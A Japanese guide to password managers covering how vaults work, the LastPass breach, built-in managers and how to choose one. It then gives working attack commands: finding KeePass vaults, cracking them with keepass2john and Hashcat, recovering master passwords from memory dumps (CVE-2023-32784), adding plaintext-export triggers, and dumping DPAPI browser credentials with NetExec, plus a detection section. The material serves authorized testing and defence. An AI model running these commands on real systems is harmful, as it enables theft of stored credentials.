---
title: パスワード管理とは？仕組み・安全性・選び方・Googleの使い方
description: パスワードマネージャーの仕組みと安全性、iPhone・Android・Windowsでの使い方、Googleのパスワード管理の場所を整理しました。LastPassの事例や攻撃の実例、今日から始める手順も紹介します。
image: /password-manager.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags: []
slug: password-manager
keyword: パスワード管理
ai_label: translated
---
**パスワードマネージャー**（パスワード管理アプリ）は、すべてのパスワードを暗号化されたアーカイブに保存し、新しいパスワードを作成して、サイトへの入力も代わりに行うプログラムです。覚えるのは、マスターパスワードと呼ばれる一つだけで、アカウントごとに長くて違うパスワードを使えます。ほとんどの人にとって安全で、同じパスワードの使い回しよりずっとましです。ただし弱点ははっきりしています。開いた状態のアーカイブを手に入れられると、すべてを取られてしまいます。ここでは仕組み、選び方、Googleのパスワードマネージャーの場所を説明します。さらに、よく省かれがちな部分として、ペネトレーションテスト（許可を得て行うシミュレーション攻撃）でどう攻撃されるのか、そして読者にとって何が変わるのかも扱います。

## パスワードマネージャーとは？仕組みを解説

金庫の中に、サイトごとに一枚ずつ紙が入っているところを想像してください。そこには、アドレス、ユーザー名、パスワードが書かれています。この金庫は *vault*（アーカイブ）と呼ばれ、暗号化されたファイルです。開くには**マスターパスワード**（*master password*）だけが必要です。

マスターパスワードは、そのままの形では使われません。わざと処理が遅い関数、KDF（鍵導出関数）が、アーカイブを開く鍵へと変換します。利用者にとっては一瞬の待ち時間ですが、何百万ものパスワードを試す攻撃者にとっては、その一瞬が試行のたびに繰り返されます。

![サイトにアクセスしたときに起きること](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDUxNCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDvoh6rliIYgfCDjg5Hjgrnjg6/jg7zjg4njg57jg43jg7zjgrjjg6Pjg7wgfCDjgrXjgqTjg4gmcXVvdDssICZxdW90OzEgJmd0OyAyIHwg44Oe44K544K/44O844OR44K544Ov44O844OJ44G+44Gf44Gv5oyH57SLJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IOerr+acq+S4iuOBp+mWi+OBi+OCjOOBn+OCouODvOOCq+OCpOODliZxdW90OywgJnF1b3Q7MSAmZ3Q7IDMgfCDjg63jgrDjgqTjg7Pjg5rjg7zjgrjjgpLplovjgY8mcXVvdDssICZxdW90OzIgJmd0OyAzIHwg44Ki44OJ44Os44K544GM5LiA6Ie077ya44OR44K544Ov44O844OJ44KS5YWl5YqbJnF1b3Q7LCAmcXVvdDshIDMgJmd0OyAyIHwg44Ki44OJ44Os44K544GM6YGV44GG77ya5o+Q5qGI44Gq44GXJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjUxNCIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTAwIiB4Mj0iMTAxLjMzMyIgeTI9IjUwMiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDAiIHgyPSIyODAiIHkyPSI1MDIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjEwMCIgeDI9IjQ1OC42NjciIHkyPSI1MDIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSIzMi42NzU5IiB5PSIxMTQiIHdpZHRoPSIzMTUuOTgyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjEzNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4g44Oe44K544K/44O844OR44K544Ov44O844OJ44G+44Gf44Gv5oyH57SLPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTYzIiB4Mj0iMjc2IiB5Mj0iMTYzIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI0Mi4zMDU5IiB5PSIxODciIHdpZHRoPSIyOTYuNzIyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIwOSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4g56uv5pyr5LiK44Gn6ZaL44GL44KM44Gf44Ki44O844Kr44Kk44OWPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIyMzYiIHgyPSIxMDUuMzMzIiB5Mj0iMjM2IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNjAuNTI5IiB5PSIyNjAiIHdpZHRoPSIyMzguOTQyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjgyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiDjg63jgrDjgqTjg7Pjg5rjg7zjgrjjgpLplovjgY88L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIzMDkiIHgyPSI0NTQuNjY3IiB5Mj0iMzA5IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMTEuMzQzIiB5PSIzMzMiIHdpZHRoPSIzMTUuOTgyIiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjM1NSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4g44Ki44OJ44Os44K544GM5LiA6Ie077ya44OR44K544Ov44O844OJ44KSPC90ZXh0PgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjM3OCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+5YWl5YqbPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSI0MDUiIHgyPSI0NTQuNjY3IiB5Mj0iNDA1IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMzAuNjAzIiB5PSI0MjkiIHdpZHRoPSIyNzcuNDYyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjQ1MSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+NS4g44Ki44OJ44Os44K544GM6YGV44GG77ya5o+Q5qGI44Gq44GXPC90ZXh0PgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iNDc4IiB4Mj0iMjg0IiB5Mj0iNDc4IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxMDEuMzMzIiB5PSI2OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+6Ieq5YiGPC90ZXh0PgogIDxyZWN0IHg9IjE5OC42NjciIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7jg5Hjgrnjg6/jg7zjg4njg548L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI4MS41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7jg43jg7zjgrjjg6Pjg7w8L3RleHQ+CiAgPHJlY3QgeD0iMzc3LjMzMyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI2OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+44K144Kk44OIPC90ZXh0Pgo8L3N2Zz4K)

最後のステップは、暗号化と同じくらい重要です。プログラムは、今開いているページの実際のアドレスと、保存済みのアドレスを照合します。よくできた偽物のページに来てしまった場合、人間は騙されることがありますが、プログラムは通常何も提案しません。その沈黙こそが警告です。パスワードを手で入力しようとしないでください。

パスワードだけでなく、[パスキー](/ja/articles/passkey/)（パスワードに代わるアクセスキー）、クレジットカード、メモ、確認コードも保存できます。

## パスワードマネージャーは安全ですか？

はい、大半の人にとっては安全です。英国の国家サイバーセキュリティセンター（NCSC）も推奨していますが、欠点があることも認めています。攻撃者にとって魅力的な標的であり、過去には攻撃が成功した例もあり、今後も起こるでしょう。

比べるべきは完璧さではなく、今の自分のやり方です。

| 状況 | パスワードマネージャーなし | パスワードマネージャーあり |
| --- | --- | --- |
| 登録しているサイトが侵害される | パスワードを使い回していた場合、同じ組み合わせがほかのサイトでも試される | 変更するパスワードは一つだけ |
| 偽のログインページに着く | 自分で見分けるしかない | アドレスが違うため、パスワードを提案しない |
| マルウェアがパソコンで動いている | 入力した内容とブラウザが保存した内容が盗まれる | アーカイブが開いている間は、すべて盗まれることがある |
| パスワードを忘れる | サイトごとに再設定する | それがマスターパスワードなら、アーカイブを失うおそれがある |

一行目が、使う理由です。盗まれたパスワードを別のサイトで試すことはクレデンシャルスタッフィングと呼ばれ、もっとも安上がりな攻撃の一つです。自分のパスワードがすでに出回っていないかは、[Have I Been Pwned](/ja/articles/have-i-been-pwned/)で確認できます。

三行目が本当の限界です。感染済みのパソコンでは、どのパスワードマネージャーも守ってくれません。

### 2022年のLastPassのアーカイブ窃取

選ぶ前に知っておきたい事例です。2022年8月25日、LastPassは開発環境への不正侵入を公表しました。11月30日には、さらに深刻な二件目を公表します。盗んだ者は、一部の顧客のアーカイブの暗号化済みコピーと、ほかの個人データを入手していました。

盗まれた暗号化アーカイブは、それだけでは開きません。しかし、**試行回数の制限がなく、誰にも気づかれずに**攻撃することができます。KrebsOnSecurityが引用した研究者によると、その後の暗号資産の盗難被害者の多くには、三つの共通点がありました。

- マスターパスワードが弱い。
- 古いアカウントで、反復回数（処理が遅い関数を回す回数）が少ない保護のままになっている。
- ウォレットのリカバリーフレーズがメモに保存されている。

2025年3月、米国の連邦捜査当局は、1億5,000万ドルの窃盗事件について、同じ結論に達したとする文書を出しました。これに対しLastPassは、両者の関連を示す決定的な証拠はないと回答しています。

この教訓はどの製品にも当てはまります。アーカイブは流出しうるため、**マスターパスワードだけで持ちこたえられる必要があります**。

### マスターパスワードを忘れたらどうなりますか？

製品によります。鍵を持っているのが自分だけの場合、サポートでもアーカイブを開き直すことはできません。パスワードを登録する前に「リカバリー」の項目を探し、用意されている方法を準備してください。リカバリーコード、緊急連絡先、印刷した用紙などです。それらは鍵のかかる場所に、パソコンから離して保管しましょう。

## Chromeのパスワード管理はどこにあるのか

それが**Googleのパスワードマネージャー**で、ChromeとAndroidに最初から組み込まれています。何もインストールする必要はありません。Chromeから「パスワードを保存しますか？」と聞かれて「はい」と答えていれば、すでに使っています。

| 現在の場所 | 開き方 |
| --- | --- |
| どのブラウザからでも | `passwords.google.com` を開いて、アカウントにログインします |
| パソコンのChrome | アドレスバーに `chrome://password-manager/settings` と入力します |
| パソコンのChrome、メニューから | 「その他」、次に**パスワードと自動入力**、次に**Googleのパスワードマネージャー** |
| Android | 設定、Google、次にパスワードマネージャーの項目。経路は機種（メーカー）によって異なります |

そこでは、保存済みのパスワードを確認、編集、書き出しできます。また**パスワード チェックアップ**を実行すると、流出に含まれていたパスワードを知らせてくれます。

### Googleのパスワードマネージャーは安全ですか？

パスワードは、通信中もサーバー上でも暗号化されています。ただし通常のモードでは、鍵はGoogleアカウントの中にあります。パスワードが必要なときに鍵を使うのはGoogleです。つまり、Googleアカウントに侵入されると、すべてに到達されるおそれがあります。

差が出る設定は二つあります。

1. Googleアカウントで**2段階認証**を設定します。パスキーか物理セキュリティキーを使うとさらに良いです。
2. パスワードマネージャーの設定で**デバイス上での暗号化**（オンデバイス暗号化）を有効にします。鍵は自分が持ち、Googleはパスワードを読めなくなります。ただし注意が必要です。一度有効にすると[解除できません](https://support.google.com/accounts/answer/11350823?hl=ja)。鍵をなくすと、パスワードも失うおそれがあります。

### GoogleのパスワードマネージャーのPINは何に使うのか

パソコンやiPhoneで最初にパスキーを保存すると、Chromeが作成を求めてきます。PINは、新しい端末でパスキーを使うときと、本人であることを確認するために使われます。SIMのPINでも、Googleアカウントのパスワードでもありません。

忘れてしまった場合は、そのマネージャーを使ったことのある端末でChromeを開き、設定から**GoogleのパスワードマネージャーのPINを変更**を選びます。古いPINを教えてくれる人はいません。どの端末からも回復できない場合は、パスキーを削除するしかありません。その後、サイトごとに作り直すことになります。

## iPhoneのパスワード管理アプリはどこにありますか？

iPhoneなら標準の**パスワード**アプリにあり、AndroidならGoogleのパスワードマネージャー、Windowsならマイクロソフトの機能を使えます。いずれも追加インストールは不要ですが、スマートフォンに強固な画面ロックを設定しておくことが前提です。

- **iPhone、iPad、Mac**: iOS 18とmacOS Sequoiaからは**パスワード**アプリがあります。パスワード、パスキー、Wi-Fi、確認コードを管理し、iCloudキーチェーンで端末間に同期します。PCでは、iCloud for Windowsから利用できます。
- **Android**: Googleのパスワードマネージャーがあります。Galaxyでは**Samsung Pass**も使え、生体認証で解除できます。
- **Windows**: Microsoft Password ManagerはEdgeに組み込まれ、Microsoftアカウントを使います。

iPhoneとWindows PCを併用している場合や、ブラウザを使い分けている場合は、どこでも動く別のプログラムを選ぶほうが便利です。

## 自分に合うパスワードマネージャーの選び方

ランキングは掲載しません。すべての製品を試したわけではなく、根拠なしに「ベスト」のリストを出せば広告になってしまうからです。ただし、大きく三つのタイプに分かれており、自分に合うものはすぐにわかります。

| タイプ | 例 | 向いているケース | 弱点 |
| --- | --- | --- | --- |
| ブラウザやOSに組み込み | Google, Apple, Microsoft | すぐに始めたく、一つのエコシステムにとどまる場合 | すべてが、そのアカウントに依存する |
| 別アプリ、オンラインの保管庫 | Bitwarden, 1Password, Proton Pass, Keeper, NordPass | 複数の端末を使う、または家族や同僚と共有する場合 | 保管庫はある企業のサーバーにあり、そのサーバーが侵害されるおそれがある |
| 端末内のファイル | KeePassXC, KeePass | 完全な管理を求める場合 | バックアップと同期は自分で行う |

その上で、提供元のサイトに次の質問の答えが載っているか確認してください。答えが見つからないこと自体が、一つの情報です。

1. 暗号化は自分の端末で行われ、企業はアーカイブを**読めない**か。
2. サイトのアドレスやメモも暗号化されるか、それともパスワードだけか。
3. どのKDFを、どの設定値で使っているか。**Argon2id**、または数十万回の反復を行うPBKDF2なら、良い答えといえます。古いアカウントは更新されるか。
4. パスキーまたは物理セキュリティキーによる2段階認証に対応しているか。
5. 外部による安全性監査の結果が、全文公開されているか。
6. すべてを書き出して、別のサービスに移れるか。
7. 直近のインシデントをどう説明したか。日付と詳細は、「安全」のロゴよりも価値がある。

同じ質問は、Norton、Kaspersky、Avira、Bitdefenderにも当てはまります。ウイルス対策ソフトに含まれていることは便利ですが、安全性の証明にはなりません。

### 無料のパスワードマネージャーにはどんなものがあるか

無料だからといって劣るわけではありません。**KeePassXC**と**KeePass**は無料で、ソースコードも公開されています。Google、Apple、Microsoftのマネージャーは、月額料金を求められません。**Bitwarden**をはじめ、多くのオンラインサービスには無料プランがあります。対応端末の数に制限があるかどうかは、公式サイトで確認してください。

必ず提供元の公式サイトか公式ストアからダウンロードし、アドレスを自分で入力してください。偽物のパスワードマネージャーは、すべてのパスワードをまとめて渡させる最も簡単な手口です。

## ペネトレーションテストでパスワードマネージャーはどう攻撃されるか

暗号化そのものが破られることはほとんどありません。探されるのは、置き忘れられたアーカイブ、弱いマスターパスワード、すでに開いているプログラムです。以下のことは、自分が管理するシステム上、または書面による許可を得た場合にのみ行ってください。

| 手元にあるもの | 手段 | 得られるもの |
| --- | --- | --- |
| ファイル `.kdbx` だけ | keepass2john、次にJohnまたはHashcat | マスターパスワード（弱い場合） |
| 古いKeePassのメモリダンプ | CVE-2023-32784 | マスターパスワード（先頭の一文字を除く） |
| ユーザープロファイルへの書き込み権限 | KeePass 2.54より前のトリガー | 次回の起動時に平文でのエクスポート |
| Windowsのユーザーセッション | ブラウザとDPAPI | ブラウザに保存されたパスワードとCookie |
| メールアドレスだけ | フィッシング | マスターパスワードとセッション |

MITRE ATT&CKでは、これは手法**T1555.005**に該当し、ブラウザの場合はT1555.003になります。

### KeePassのアーカイブを見つける

KeePassは企業でよく見られるケースです。アーカイブは普通のファイルなので、共有フォルダー、バックアップ、添付ファイルの中に紛れ込みやすいのです。

```bash
# Linuxまたはマウントされた共有：アーカイブと鍵ファイル
find /mnt/share -type f \( -iname '*.kdbx' -o -iname '*.kdb' -o -iname '*.keyx' -o -iname '*.key' \) 2>/dev/null
```

```powershell
# Windows：ユーザーフォルダー内のアーカイブ、鍵ファイル、設定
Get-ChildItem C:\Users -Recurse -Force -Include *.kdbx,*.kdb,*.keyx,KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-Object FullName, LastWriteTime
```

特に `KeePass.config.xml` を `AppData\Roaming\KeePass` で確認してください。最近開いたアーカイブと、それに関連付けられた鍵ファイルを記録しています。アーカイブがサーバー上にある場合でも、どこを探せばよいかがわかります。

マシンの管理者アカウントがあれば、NetExecで同じ検索をリモートから行えます。

```bash
# KeePass.exeのプロセスと関連ファイルを探す
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_discover
```

更新日が最近であれば、使用中のアーカイブです。何年も動いていないものには、一度も変更されていないパスワードが残っていることがあるため、同じように確認が必要です。

### keepass2johnとHashcatでKeePassファイルをクラックする

アーカイブには、パスワードを検証するために必要な情報が含まれています。`keepass2john` は、John the Ripper のJumbo版に含まれており、それを1行で取り出します：

```bash
# アーカイブからクラック対象の行まで
keepass2john Vault.kdbx > vault.hash
# 鍵ファイルも見つけた場合は、それも追加する
keepass2john -k secret.keyx Vault.kdbx > vault.hash
# 単語リストを使った最初の試行
john --format=KeePass --wordlist=words.txt vault.hash
# 結果を表示
john --show vault.hash
```

KeePassXCでテスト用のアーカイブを作成し、パスワードは `autumn2024` にしました。Johnはすぐに見つけました：

```text
Loaded 1 password hash (KeePass [AES/Argon2 512/512 AVX512F])
Cost 1 (t (rounds)) is 1000000 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
autumn2024       (Vault)
```

重要なのは `Cost 4` の行です。アーカイブを保護しているKDFがわかり、それによって使うツールが決まります：

| 行の先頭 | 形式 | Hashcat |
| --- | --- | --- |
| `$keepass$*2*` | KDBX 3、AESベースのKDF | タイプ 13400 |
| `$keepass$*4*` でArgon2 | KDBX 4 | タイプ 34300（最近のバージョン） |
| `$keepass$*4*` でAES | KDBX 4 | タイプ 34301（最近のバージョン） |

```bash
# KDBX 3、単語リスト使用。--usernameでkeepass2johnが付けた名前を飛ばす
hashcat -m 13400 --username vault.hash words.txt
# 単語と年号の組み合わせ：autumn2020、autumn2021などを試す
hashcat -m 13400 --username vault.hash -a 6 base.txt '202?d'
```

二つ目のコマンドは、単語二つだけのファイルから `autumn2024` を見つけました。季節の単語に年号を足したものは、10文字あってもマスターパスワードとしては不十分です。単語リスト、ルール、マスクについては[Hashcatのガイド](/ja/articles/hashcat/)で説明しています。

うまくいかないケースは次のとおりです：

- **Hashcatで `Salt-value exception`**: 6.2.6では、Argon2を使うKDBX 4のアーカイブに対して、この応答が返ります。より新しいバージョン、または今回の検証で開けたJohnを使う必要があります。
- **正しいパスワードでも結果が出ない**: アーカイブが鍵ファイルを使っている場合があります。`-k` がないと今回の検証は失敗し、鍵ファイルを使うと成功しました。
- **`john` がKeePassの形式を認識しない**: ディストリビューションの基本版を使っています。Jumbo版が必要です。

### CVE-2023-32784 でメモリからマスターパスワードを読み取る

KeePass 2は、2.53.1までのバージョンでは、パスワード欄に入力した文字ごとに、テキストの断片がメモリに残っていました。ダンプ（メモリのコピー）があれば、先頭の一文字を除いてマスターパスワードを復元できます。アーカイブがロックされている状態でも、場合によってはプログラムを閉じた後でも動きます。プロセスのダンプ、`pagefile.sys`、`hiberfil.sys`、またはRAM全体のどれでも使えます。

```powershell
# .NETが必要。プロセスのダンプはタスクマネージャーからも作成できる
git clone https://github.com/vdohney/keepass-password-dumper
cd keepass-password-dumper
dotnet run C:\Lab\KeePass.DMP
```

結果では、各位置に候補として出てくる文字を確認してください。一つの位置に複数の候補がある場合は、ユーザーが複数のパスワードを入力していたことを示します。先頭の一文字は手作業で試します。パスワードを貼り付けて入力した場合は機能せず、KeePassXCは別のプログラムなので対象外です。この欠陥はバージョン2.54で修正されています。RAMのイメージを取得して読み取る方法は、Volatility 3のガイドで説明しています。

### KeePassのトリガーを悪用する

*トリガー*とは自動処理のことで、「アーカイブを開いたら、これを実行する」という仕組みです。2.54より前は、ユーザーの設定の中に置かれていました。そのファイルに書き込める者は、パスワードを知らなくても、次に開いたときにすべてを平文で書き出すトリガーを追加できました。これが CVE-2023-24055 の件で、製造元は異議を唱えています。同社の見方では、そのプロファイルに書き込める時点で、すでに攻撃者が勝っています。

```bash
# パスはkeepass_discoverから取得。CHECKは悪意あるトリガーが既にあるか表示する
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CHECK KEEPASS_CONFIG_PATH="$CONFIG"
# エクスポートのトリガーを追加。業務で許可されている場合のみ
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=ADD KEEPASS_CONFIG_PATH="$CONFIG"
# トリガーを削除し、エクスポートされたファイルを消去する
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CLEAN KEEPASS_CONFIG_PATH="$CONFIG"
```

エクスポートされるのは、会社のすべてのパスワードが平文で入った `export.xml` ファイルで、通常は `C:\Users\Public` に作成されます。一分たりとも放置しないでください。事前に保存先を決めておき、必ず `CLEAN` で後始末をしてください。

2.54以降、トリガーは管理者が強制適用する設定ファイルに置かれている場合にのみ有効です。ユーザーがプログラムのフォルダーに書き込めなければ、この経路は閉じられています。

### ブラウザに保存されたパスワードとDPAPI

Windowsでは、Chromium系のブラウザがパスワードをDPAPIで保護しています。DPAPIは、ユーザーの鍵で秘密情報を暗号化するWindowsの仕組みです。限界は仕組みそのものにあります。**そのユーザーとして**起動したプログラムは、Windowsに復号を依頼できてしまうのです。

```bash
# リモートマシン上のDPAPIで保護された秘密情報（ブラウザを含む）
nxc smb "$TARGET" -u "$USER" -p "$PASS" --dpapi
```

ローカル管理者の権限が必要です。結果では、まずVPN、メール、管理画面へのアクセス情報を探してください。ユーザーのセッションからは、同じ作業をSharpDPAPIとそのSharpChromeで行えます。

Chrome 127以降には、さらに**App-Bound Encryption**（アプリ紐付け暗号化）という保護があります。システム権限を持つサービスが、どのプログラムがデータを要求しているかを確認する仕組みです。最初はCookieから適用されました。盗難を不可能にするわけではありませんが、マルウェアは高い権限を得るか、Chromeに注入する必要があり、つまり目立たざるを得なくなります。

### インフォスティーラー：もっとも多い盗難手口

*インフォスティーラー*は、ブラウザのパスワード、Cookie、ウォレット、価値のありそうなファイルを数秒で集め、それを操作者に送るマルウェアです。クラックされたプログラム、偽のアップデート、コマンドの貼り付けを求めるページなどを通じて侵入してきます。

独立したパスワードマネージャーが**ロック**されていれば、見つかるのは暗号化されたアーカイブだけです。しかし、アーカイブが開いている場合や、マスターパスワードを記録するキーロガーが動いている場合は、保護が無効になります。だからこそ、自動ロックは暗号化と同じくらい重要です。盗まれたCookieがあれば、何も聞かれずにアカウントが開かれてしまいます。感染後は、セッションも必ず終了させてください。

### マスターパスワードのフィッシング

偽のページがサービスのログイン画面をそっくり再現し、マスターパスワードと確認コードを求めてきます。おとりはほとんどの場合、「アーカイブが侵害されました。すぐに確認してください」といった警告です。Evilginxのような[プロキシ](/ja/articles/proxy-guide/)を使うと、攻撃者はデータを本物のサイトに中継し、六桁のコードがあってもセッションを維持できます。

許可を得たテストでは、どれくらいの人がメッセージを通報するかを測定します。入力されたパスワードは保存しません。防御の原則は一つです。マスターパスワードは、アプリまたは拡張機能の中にだけ入力し、リンクから開いたページには絶対に入力しないことです。パスキーと物理セキュリティキーは、本物のアドレスに紐付いているため、この攻撃を止められます。そのほかの手口はフィッシングのガイドにまとめています。

### 拡張機能のクリックジャッキング

2025年、研究者のMarek Tóth氏は、悪意のあるページによって、拡張機能がサイトに重ねて表示する枠を見えなくできることを示しました。Cookieの通知を閉じたつもりが、実際にはデータ入力を承認してしまいます。CERT/CCの脆弱性情報VU#516608は、複数の製品で問題を確認しており、ブラウザと拡張機能の更新、必要に応じて自動入力の制限を推奨しています。

攻撃の基本は、従来のクリックジャッキングと同じです。ただしこの場合は、枠が通常のページの一部として扱われるため、iframeに対する従来の対策だけでは不十分です。

## パスワードマネージャーへの攻撃を検知する方法

有効な兆候は、ほとんどの場合一つです。無関係なプログラムが、アーカイブ、設定、プロセスに触れることです。

| 探すもの | 場所 | 理由 |
| --- | --- | --- |
| メモリを読むために `KeePass.exe` を開くプロセス | Sysmon、イベント10 | ダンプや鍵の抽出 |
| 通常とは違うフォルダーでの `.kdbx`、`.dmp`、`export.xml` の作成 | Sysmon、イベント11 | アーカイブのコピーまたはエクスポート |
| コマンドラインからの `*.kdbx` の検索 | Sysmon、イベント1 | アーカイブの捜索 |
| Chromeでの復号失敗 | アプリケーションログ、ソースChrome、イベント257 | 別のプログラムがデータを読もうとしている |
| 新しい端末からのオンラインアーカイブへのアクセス | サービスのログ | マスターパスワードまたはセッションが盗まれた可能性 |

```powershell
# ユーザー設定に残ったトリガー
Get-ChildItem C:\Users\*\AppData\Roaming\KeePass\KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-String -Pattern '<Trigger>'
# Chromeの保護の検証失敗
Get-WinEvent -FilterHashtable @{LogName='Application'; ProviderName='Chrome'; Id=257} -ErrorAction SilentlyContinue
```

最初のコマンドは、何も表示されないはずです。もし行が見つかった場合は、そのトリガーをユーザー本人が作成したかを確認してください。イベント257は、別のコンピューターに移動したプロファイルからも発生します。これは手がかりであり、確定した証拠ではありません。

